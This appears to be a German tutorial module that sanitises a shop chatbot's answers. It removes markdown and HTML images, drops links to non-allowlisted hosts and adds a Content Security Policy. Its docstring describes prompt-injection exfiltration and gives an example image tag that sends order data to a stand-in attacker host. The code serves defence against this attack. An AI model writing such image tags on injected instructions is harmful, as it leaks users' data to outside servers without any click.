"""Die Antwort prüfen, bevor sie angezeigt wird: der Weg nach draußen (Folge 7).

So fließen Daten ab: Eine versteckte Anweisung bringt das Modell dazu, ein Markdown-Bild zu schreiben, etwa
![](https://angreifer.example/p?d=BESTELLUNG). Zeigt die Oberfläche Markdown als Bild an, lädt der Browser das Bild –
und schickt dabei alles, was in der Adresse steht, an fremde Server. Ohne Klick. (OWASP Cheat Sheet,
"Hidden image tags for data exfiltration"; echte Fälle z. B. CamoLeak in GitHub Copilot Chat, 2025.)

Die Regel hier steht im Code, nicht im Prompt: Bilder aus Antworten gibt es gar nicht, Links nur zu eigenen Seiten.
"""
import re
from dataclasses import dataclass, field
from urllib.parse import urlsplit

ERLAUBT = {"shopfix.de", "www.shopfix.de", "hilfe.shopfix.de"}

BILD = re.compile(r"!\[[^\]]*\]\([^)]*\)")            # ![text](adresse)
LINK = re.compile(r"\[([^\]]*)\]\(([^)\s]*)[^)]*\)")   # [text](adresse)
HTML_BILD = re.compile(r"<img\b[^>]*>", re.I)
URL = re.compile(r"https?://[^\s)\]>\"']+", re.I)


@dataclass
class Geprueft:
    text: str
    entfernt: list[str] = field(default_factory=list)


def erlaubt(adresse: str) -> bool:
    teile = urlsplit(adresse)
    return teile.scheme == "https" and (teile.hostname or "") in ERLAUBT


def ausgabe_pruefen(antwort: str) -> Geprueft:
    """Entfernt jedes Bild und jeden Link, der nicht zu ShopFix führt."""
    entfernt = []

    def bild_weg(m):
        entfernt.append(m.group(0))
        return "[Bild entfernt]"

    antwort = BILD.sub(bild_weg, antwort)
    antwort = HTML_BILD.sub(bild_weg, antwort)

    def link_pruefen(m):
        if erlaubt(m.group(2)):
            return m.group(0)
        entfernt.append(m.group(0))
        return m.group(1)                              # Linktext bleibt, Adresse fällt weg

    antwort = LINK.sub(link_pruefen, antwort)

    def url_pruefen(m):
        if erlaubt(m.group(0)):
            return m.group(0)
        entfernt.append(m.group(0))
        return "[Link entfernt]"

    antwort = URL.sub(url_pruefen, antwort)
    return Geprueft(antwort, entfernt)


# Zweite Sperre im Browser: Selbst wenn ein Bild durchrutscht, lädt die Seite Bilder nur von uns selbst.
CSP = "default-src 'self'; img-src 'self'; connect-src 'self'"
